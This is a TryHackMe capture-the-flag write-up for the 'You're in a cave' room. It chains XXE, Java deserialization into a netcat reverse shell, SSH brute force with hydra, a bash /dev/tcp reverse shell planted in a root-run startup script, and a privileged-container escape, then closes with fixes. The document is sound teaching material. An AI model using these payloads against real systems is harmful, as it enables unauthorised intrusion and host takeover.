> This writeup is available in two languages: **English** | [Português (Brasil)](writeup-pt-br.md)

# You're in a cave (TryHackMe)

Writeup for the [You're in a cave](https://tryhackme.com/room/inacave) room, from the web entry point to the host's disk. Passwords, flags and answers are shown as `[REDACTED]`.

The machine's IP changes along the text because I had to restart the room a few times. Replace it with yours. `YOUR_IP` is your VPN address (`ip a show tun0`).

## Summary

| Step | What made it possible |
|---|---|
| Web → `cave` | XXE and insecure deserialization in Java |
| `cave` → `door` | Predictable password, generated from a regex |
| `door` → `skeleton` | Private key exposed over HTTP, with its password in a `.txt`, and the item from `oldman.gpg` in the `INVENTORY` variable |
| `skeleton` → container root | `start.sh` runs as root but belongs to `skeleton` |
| Container → host disk | Privileged container |

## Contents

1. [Recon](#1-recon)
2. [XXE in action.php](#2-xxe-in-actionphp)
3. [Port 3333](#3-port-3333)
4. [Reverse shell as cave](#4-reverse-shell-as-cave)
5. [From cave to door](#5-from-cave-to-door)
6. [The password hidden in info.txt](#6-the-password-hidden-in-infotxt)
7. [Looking for the private key](#7-looking-for-the-private-key)
8. [Opening oldman.gpg](#8-opening-oldmangpg)
9. [Defeating the skeleton](#9-defeating-the-skeleton)
10. [From skeleton to root](#10-from-skeleton-to-root)
11. [Getting out of the container](#11-getting-out-of-the-container)
12. [Fixes](#12-fixes)

## 1. Recon

We start with RustScan:

![RustScan results](../images/01-rustscan.png)

```text
PORT     STATE SERVICE      REASON
80/tcp   open  http         syn-ack ttl 62
2222/tcp open  EtherNetIP-1 syn-ack ttl 62
3333/tcp open  dec-notes    syn-ack ttl 62
```

Opening each port in the browser:

![Port 80, with a text box](../images/02-porta-80.png)
![Port 2222, no page](../images/03-porta-2222.png)
![Port 3333, with a message](../images/04-porta-3333.png)

Port 80 has an input box. Port 3333 answers with a message:

```text
You find yourself in a cave, what do you do?
Nothing happens
```

Port 2222 is SSH, and without credentials it can wait.

I ran gobuster against port 80 and it found these paths:

```text
search               (Status: 200) [Size: 197]
attack               (Status: 200) [Size: 181]
lamp                 (Status: 200) [Size: 261]
matches              (Status: 200) [Size: 249]
walk                 (Status: 200) [Size: 161]
```

They look like actions from a text RPG. But typing any of them into the box on the page redirects us to `/action.php` with a 400 error:

![400 error on action.php](../images/05-action-400.png)

There are two ways to go from here: look at the request in Burp, or talk to port 3333 with netcat. Both matter for understanding the room.

## 2. XXE in action.php

I captured the port 80 request in Burp and sent it to Repeater:

```http
POST /action.php HTTP/1.1
Host: 10.66.154.81
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Content-Type: application/x-www-form-urlencoded

action=walk
```

Since `action.php` rejected the normal form format, I decided to try XML, using the [XXE payloads from PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection). I deleted `action=walk` and put the basic test in the body:

```xml
<!--?xml version="1.0" ?-->
<!DOCTYPE replace [<!ENTITY example "Doe"> ]>
<userInfo>
  <firstName>John</firstName>
  <lastName>&example;</lastName>
</userInfo>
```

![The server accepts the XML and answers 200](../images/06-xxe-teste.png)

The 400 became a 200, so the server is processing XML. The next test is reading a file:

```xml
<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]><root>&test;</root>
```

`/etc/passwd` came back in the response, including this line:

```text
cave:x:1000:1000:,,,:/home/cave:/bin/bash
```

We can read files and we have a username. What's missing is a file worth reading.

## 3. Port 3333

Nmap couldn't identify this service, so I connected manually and used the words gobuster had found:

```bash
nc TARGET_IP 3333
```

![walk, attack and lamp on port 3333](../images/07-netcat-comandos.png)

`lamp` returns a list of files, and one of them is `RPG.java`. The XXE lets us read its source. The list doesn't show the folder, but the file is in `/home/cave/src`, the same path that shows up later in the `ps` output in section 10:

```xml
<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:////home/cave/src/RPG.java'>]><root>&test;</root>
```

![RPG.java source in the Burp response](../images/08-rpg-java.png)

The interesting part is in `main`:

```java
String s = scanner.nextLine();
URL url = new URL("http://cave.thm/" + s);
URLConnection con = url.openConnection();
InputStream in = con.getInputStream();
// ...
string = string.replace("\n", "").replace("\r", "").replace(" ", "");
Action action = (Action) Serialize.fromString(string);
action.action();
serverPrintOut.println(action.output);
```

The service makes a GET request to `http://cave.thm/<input>`, takes the response and deserializes it as an `Action`. Then `action()` runs `/bin/sh -c "echo \"<command>\""`. If I control `command`, I have command execution.

What gives me control over the response is `action.php`, which echoes back the content of the XML it receives. So I make port 3333 fetch `action.php?<xml>MY_OBJECT</xml>`.

## 4. Reverse shell as cave

I used `RPG.java` itself to generate the Base64 of an `Action` carrying the reverse shell. Its `main` became:

```java
String ip = "YOUR_IP"; // ip a show tun0
String cmd = "trying\";rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc "
        + ip + " 1234 >/tmp/f;echo \"";

String str = Serialize.toString(new Action("abc", cmd));
System.out.println(str);
```

The quotes at the start and end of `cmd` close and reopen the ones around `echo`, so whatever is in between runs as a command. I compiled it with JDK 8, because the service uses 1.8.0_251. JDoodle works too.

Sending the raw Base64 doesn't work, and all we get is `Nothing happens`. The `+` in Base64 is read as a space during URL decoding, and then `.replace(" ", "")` deletes that space, which corrupts the object. The solution is to percent-encode it first: `%2B` only becomes `+` when decoded, so it arrives intact. The same goes for `/` (`%2F`) and `=` (`%3D`).

To avoid doing this by hand every time, I wrote a script:

```python
b64 = input("Base64: ").strip()
enc = b64.replace("+", "%2B").replace("/", "%2F").replace("=", "%3D")
print("action.php?<xml>" + enc + "</xml>")
```

![The script takes the Base64 and returns the finished line](../images/09-payload-encode.png)

Both files are in [`code/`](../code/). The base of `RPG.java` is from the room's author. The version with a configurable IP and `arrumar.py` are mine.

With a listener open on 1234, I connected to port 3333 and pasted the line:

![Listener waiting on port 1234](../images/10-listener.png)
![Reverse shell received](../images/11-reverse-shell.png)

We're in as `cave`.

## 5. From cave to door

There are three users in `/home`: `cave`, `door` and `skeleton`.

![Users in /home](../images/12-home.png)

`cave`'s `info.txt` is the first flag, and it's also the hint for the next user: a regex describing the door's password.

![First flag](../images/13-flag-01.png)

If the password follows a regex, we can generate every possibility. I used [exrex](https://github.com/asciimoo/exrex), a tool I learned about in [this article](https://www.sjoerdlangkemper.nl/2017/05/10/generating-password-list-with-regexes/):

```bash
python3 exrex.py -o passwords.txt '[REDACTED]'
```

![Generating the wordlist with exrex](../images/14-exrex.png)

That gave a list of 1296 passwords, small enough to try against SSH on port 2222:

```bash
hydra -l door -P passwords.txt TARGET_IP ssh -s 2222 -t 60 -I
```

![door's password found by hydra](../images/15-hydra.png)

This password already allowed logging in over SSH, which is the more stable route and the one I ended up using later. Here I stayed in the reverse shell I had open and switched users with `su`. For that, I first needed a real terminal:

```bash
python -c 'import pty;pty.spawn("/bin/bash")'
```

![Shell with a TTY](../images/16-tty.png)
![Switching to door](../images/17-su-door.png)

## 6. The password hidden in info.txt

There are three files in `door`'s home:

```console
door@cave:~$ ls
info.txt  oldman.gpg  skeleton
door@cave:~$ ./skeleton
You cannot defeat the skeleton with your current items, your inventory is empty.
door@cave:~$ cat info.txt
After using your brute force against the door you broke it!
You can see that the cave has only one way, in your right you see an old man speaking in charades and in front of you there's a fully armed skeleton.
It looks like the skeleton doesn't want to let anyone pass through.
```

If there's a `.gpg`, there has to be a key or a password somewhere. The only text file in the folder is `info.txt`, so I started there, this time with `cat -v`, which shows control characters:

![cat -v reveals an extra line](../images/18-cat-v.png)

A line that plain `cat` didn't show appeared, with the private key's password. It ends with `^[[A`, the sequence that moves the terminal cursor up. The next sentence gets written over the password, which is why it vanishes from the screen.

Two other commands help you get suspicious of a file like this: `file`, which reports escape sequences, and `wc -c`, to compare the size with the visible text.

## 7. Looking for the private key

We have the password but not the key. First I checked whether `door` already had it, and what `oldman.gpg` said about itself:

```console
door@cave:~$ gpg --list-secret-keys
gpg: directory '/home/door/.gnupg' created
gpg: keybox '/home/door/.gnupg/pubring.kbx' created
gpg: /home/door/.gnupg/trustdb.gpg: trustdb created
door@cave:~$ gpg --list-packets oldman.gpg
gpg: encrypted with RSA key, ID D5A213D292A0A259
gpg: decryption failed: No secret key
# off=0 ctb=85 tag=1 hlen=3 plen=396
:pubkey enc packet: version 3, algo 1, keyid D5A213D292A0A259
        data: [3071 bits]
```

gpg created the keyring right then, so `door` had never used GPG. And the `pubkey enc packet` shows the file was encrypted with a public key, so only the private key with ID `D5A213D292A0A259` opens it.

I searched for files that looked like keys and found nothing useful. The key could be somewhere `door` can't read, so I listed exactly those directories:

```console
door@cave:~$ find / -type d ! -readable -not -path "/proc/*" -not -path "/sys/*" 2>/dev/null
/etc/ssl/private
/run/sudo
/root
/home/cave/.cache
/home/cave/.local/share
/home/skeleton
/var/cache/apt/archives/partial
/var/cache/ldconfig
/var/cache/private
/var/log/apache2
/var/log/private
/var/lib/apt/lists/partial
/var/lib/php/sessions
/var/lib/private
/var/www/adventurer
```

Almost everything there is standard on Linux. Leaving the homes aside, what remains is `/var/www/adventurer`.

```console
door@cave:/var/www$ ls -la /var/www; ps aux | grep -i apache
drwxr-x--- 2 root www-data 4096 Aug 26  2020 adventurer
drwxr-xr-x 1 root root     4096 Aug 27  2020 html
root        48  0.0  0.9 195800 19236 ?        Ss   17:05   0:00 /usr/sbin/apache2 -k start
www-data    56  0.0  0.4 196056  8368 ?        S    17:05   0:00 /usr/sbin/apache2 -k start
```

The `www-data` group can read the folder, and that's the user Apache serves requests as. `door` can't open it, but the website might hand it over.

The folder sits next to `html` rather than inside it, which suggests a separate virtual host. `RPG.java` already used the `cave.thm` domain, so I tried `adventurer.cave.thm`. On Kali:

```bash
echo "TARGET_IP cave.thm adventurer.cave.thm" | sudo tee -a /etc/hosts
```

![Directory listing with adventurer.priv](../images/19-index-adventurer.png)

Apache has directory listing enabled, and the key is there for anyone to download:

```bash
wget http://adventurer.cave.thm/adventurer.priv
```

## 8. Opening oldman.gpg

Before importing it, I compared the key's ID with the one in the file:

```console
$ gpg --list-packets adventurer.priv | grep -i keyid
        keyid: FFF6C0EECD850FDC
:signature packet: algo 1, keyid FFF6C0EECD850FDC
        keyid: D5A213D292A0A259
:signature packet: algo 1, keyid FFF6C0EECD850FDC
```

The second ID is the one `oldman.gpg` asks for. It's the right key.

I chose to bring `oldman.gpg` to Kali instead of taking the key to the target. The file is small, `door` has SSH, and gpg often has trouble asking for a password in a limited shell.

```console
$ scp -P 2222 door@cave.thm:oldman.gpg .
$ gpg --import adventurer.priv
gpg: key FFF6C0EECD850FDC: public key "adventurer <adventurer@cave.com>" imported
gpg: key FFF6C0EECD850FDC: secret key imported
$ gpg --decrypt oldman.gpg
gpg: encrypted with rsa3072 key, ID D5A213D292A0A259, created 2020-08-26
      "adventurer <adventurer@cave.com>"
gpg: Note: secret key D5A213D292A0A259 expired at Fri 26 Aug 2022 07:07:51 PM EDT
IT'S DANGEROUS TO GO ALONE! TAKE THIS [REDACTED]
```

The password is the one hidden in `info.txt`. The expired key warning doesn't stop it from decrypting.

## 9. Defeating the skeleton

We have an item, but how do you hand an item to a program? The binary can be executed but not read. The only hint it gives is the empty inventory message.

But I had already picked up an item in this room: the lamp. According to `RPG.java`, each action is a Base64 object served on port 80, so I opened `lamp` to see what "grabbing" it does:

```console
$ curl -s http://cave.thm/lamp | tr -d '\r\n ' | base64 -d | strings
Action
commandt
Ljava/lang/String;L
nameq
outputq
aYou grab a lamp, and it gives enough light to search around
`ls;export INVENTORY=lamp:$INVENTORY`t
lampt
```

The inventory is the `INVENTORY` environment variable. The `ls` explains the file list that showed up at the beginning. The `export` runs inside backticks, in a subshell that ends right after, so the lamp was never kept.

Back as `door`, all it takes is running `export` in the same shell that will execute the program:

```console
door@cave:~$ export INVENTORY=[REDACTED]; ./skeleton
skeleton:[REDACTED]
door@cave:~$ su skeleton
```

## 10. From skeleton to root

```console
skeleton@cave:~$ cat info.txt
After successfully defeating the skeleton with the [REDACTED] you went forward.
In front of you there's a big opening and after it there's a huge tree that seems magical, you can feel the freedom!
But although you can see it, you can't go to it because there's an invisible wall that keeps you from getting to the root of the tree.
skeleton@cave:~$ sudo -l
User skeleton may run the following commands on localhost:
    (root) NOPASSWD: /bin/kill
```

`kill` doesn't open a shell or write to files. It only helps if I can take down something that runs again as root, and if I can change that something first.

At this point my terminal crashed, and port 3333 stopped answering because it was still stuck on the old reverse shell. I switched to logging in directly over SSH:

```bash
ssh -p 2222 skeleton@cave.thm
```

### What to take down

```console
skeleton@cave:~$ ps -ef --forest
UID        PID  PPID  C STIME TTY          TIME CMD
root         1     0  0 17:04 pts/0    00:00:00 /bin/bash /root/start.sh
root        21     1  0 17:05 ?        00:00:00 sshd: /usr/sbin/sshd [listener] 0 of 10-100 startups
root        48     1  0 17:05 ?        00:00:00 /usr/sbin/apache2 -k start
root        63     1  0 17:05 pts/0    00:00:00 su - cave -c cd /home/cave/src; ./run.sh
cave        77    66  0 17:05 ?        00:00:06          \_ java -cp .:commons-io-2.7.jar RPG
```

(trimmed output)

PID 1 should be `systemd`, and here it's a script. The process list is also tiny. Everything points to a container, and in a container, when PID 1 ends, the container stops. If it's set to restart, `/root/start.sh` runs again as root.

### What to change

```console
skeleton@cave:~$ find / -writable ! -type l -not -path "/proc/*" -not -path "/sys/*" -not -path "/dev/*" -not -path "/home/skeleton*" 2>/dev/null
/run/lock
/tmp
/var/tmp
/var/lib/php/sessions
/opt/link
skeleton@cave:~$ ls -l /opt/link
lrwxrwxrwx 1 skeleton skeleton 16 Aug 27  2020 startcon -> ../root/start.sh
```

`/opt/link` isn't standard, and the link inside it mentions the same `start.sh` as PID 1. From `/opt/link`, the relative path resolves to `/opt/root/start.sh`, so the link doesn't reach the right file. But the name is enough to try it directly:

```console
skeleton@cave:/opt/link$ ls -ld /root; ls -l /root/start.sh
drwx--x--x 1 root root 4096 Aug 28  2020 /root
-rwxrwx--- 1 skeleton skeleton 107 Aug 25  2020 /root/start.sh
```

I can't list `/root`, but the `x` lets me traverse the folder and open a file whose name I know. And the owner of `start.sh` is `skeleton`. Root executes a script that I can edit.

```console
skeleton@cave:/opt/link$ cp /root/start.sh ~/start.sh.bak; cat -v /root/start.sh
#!/bin/bash

service ssh start
service apache2 start
su - cave -c "cd /home/cave/src; ./run.sh"

/bin/bash
```

The `su` line starts the port 3333 server, which runs forever. Anything after it wouldn't execute, so the reverse shell has to go before it, with `&` so it doesn't block the rest:

```bash
sed '5i bash -c "bash -i >& /dev/tcp/YOUR_IP/4444 0>&1" &' ~/start.sh.bak > /root/start.sh; cat -v /root/start.sh
```

I used the backup as the source because `sed -i` needs to create a temporary file in the same folder, and I can't write to `/root`.

### Forcing the restart

With `nc -lvnp 4444` open on Kali, I tried the direct route:

```bash
sudo /bin/kill 1
```

I waited about 5 minutes and nothing happened. Not even the SSH session dropped. The kernel protects PID 1: a signal sent from inside the container is discarded if the process has no handler for it.

Since I couldn't kill the script, I tried to make it finish. It was waiting on `su`, which is an ordinary process:

```console
skeleton@cave:/opt/link$ sudo /bin/kill -9 $(pgrep -o -f "su - cave")
Connection to cave.thm closed by remote host.
```

The connection dropped immediately. That needs an explanation, because the original script still has a `/bin/bash` after `su`. PID 1 was attached to a terminal (`pts/0`), so that bash should have opened and kept the container up.

What changed was my edit. Bash doesn't load the whole script into memory: it reads it bit by bit and keeps track of where it stopped. While it was waiting on `su`, I wrote over the same file, which went from 107 to 165 bytes. When `su` died, bash went back to its old position, which now fell in the middle of the reverse shell line. From there on the quotes no longer match, and the script ends with a syntax error before reaching `/bin/bash`:

```text
start.sh: line 7: unexpected EOF while looking for matching `"'
```

That error comes from a local reproduction with the same files. Without the edit, the same test stops at `/bin/bash` and stays alive, and that bash would have to be killed too.

With PID 1 gone, the container stopped, restarted and read the new `start.sh` from the beginning. The shell reached Kali:

```console
$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [YOUR_IP] from (UNKNOWN) [10.66.178.22] 48864
root@cave:/#
```

This stage's flag is in `/root/info.txt`: `[REDACTED]`.

## 11. Getting out of the container

The text with the flag warns that it isn't over: *"you still feel ... contained, inside this cave"*. To confirm the container and see what this root can do:

```console
root@cave:~# cat /proc/1/cgroup; grep CapEff /proc/self/status
12:hugetlb:/docker/6c1115081ba4f0c04a9d2c8e883e327e7c07a9ce193732a9c331d68fca68a02b
11:blkio:/docker/6c1115081ba4f0c04a9d2c8e883e327e7c07a9ce193732a9c331d68fca68a02b
...
CapEff: 0000003fffffffff
```

It's Docker, with every capability enabled. Docker's default would be `00000000a80425fb`. This is typical of a privileged container, which also sees the host's disks:

```console
root@cave:~# cat /proc/partitions; ls -l /dev/xvd*
major minor  #blocks  name
 202      112    1048576 xvdh
 202        0   10485760 xvda
 202        1       1024 xvda1
 202        2   10482688 xvda2
brw-rw---- 1 root disk 202,   0 Dec 29 20:49 /dev/xvda
brw-rw---- 1 root disk 202,   1 Dec 29 20:49 /dev/xvda1
brw-rw---- 1 root disk 202,   2 Dec 29 20:49 /dev/xvda2
brw-rw---- 1 root disk 202, 112 Dec 29 20:49 /dev/xvdh
```

`xvda2` is 10 GB and takes up almost the whole disk, so that's where the system should be. I mounted it and compared the two hostnames:

```console
root@cave:~# mkdir -p /mnt/host; mount /dev/xvda2 /mnt/host
root@cave:~# cat /etc/hostname /mnt/host/etc/hostname
cave
outside
root@cave:~# ls /mnt/host/root
info.txt
snap
```

The host is called `outside`. The last flag is in `/mnt/host/root/info.txt`: `[REDACTED]`.

This gives me root access to the host's disk, but not a shell on the host. Running `chroot /mnt/host /bin/bash` would swap my process's root for the host's, and I'd be using its files and programs. Even so, the process would stay in the container's namespaces, with the container's processes and network. A shell on the host needs a process created on the outside. termack's writeup gets a shell another way, abusing the cgroups `release_agent`.

## 12. Fixes

- Disable external entities in `action.php`'s XML parser.
- Don't deserialize objects that come from outside or build shell commands from their contents.
- Use random passwords and limit SSH attempts.
- Move the private key out of Apache's folder and turn off directory listing.
- Make root the owner of `start.sh`, with no write access for other users.
- Remove the `sudo` rule for `/bin/kill`.
- Run the container without `--privileged`.

## References

- [termack's writeup](https://termack.github.io/thm_writeups/inacave.html), which I used as support from the `door` user onward
- [PayloadsAllTheThings: XXE Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection)
- [Generating password lists with regexes](https://www.sjoerdlangkemper.nl/2017/05/10/generating-password-list-with-regexes/)
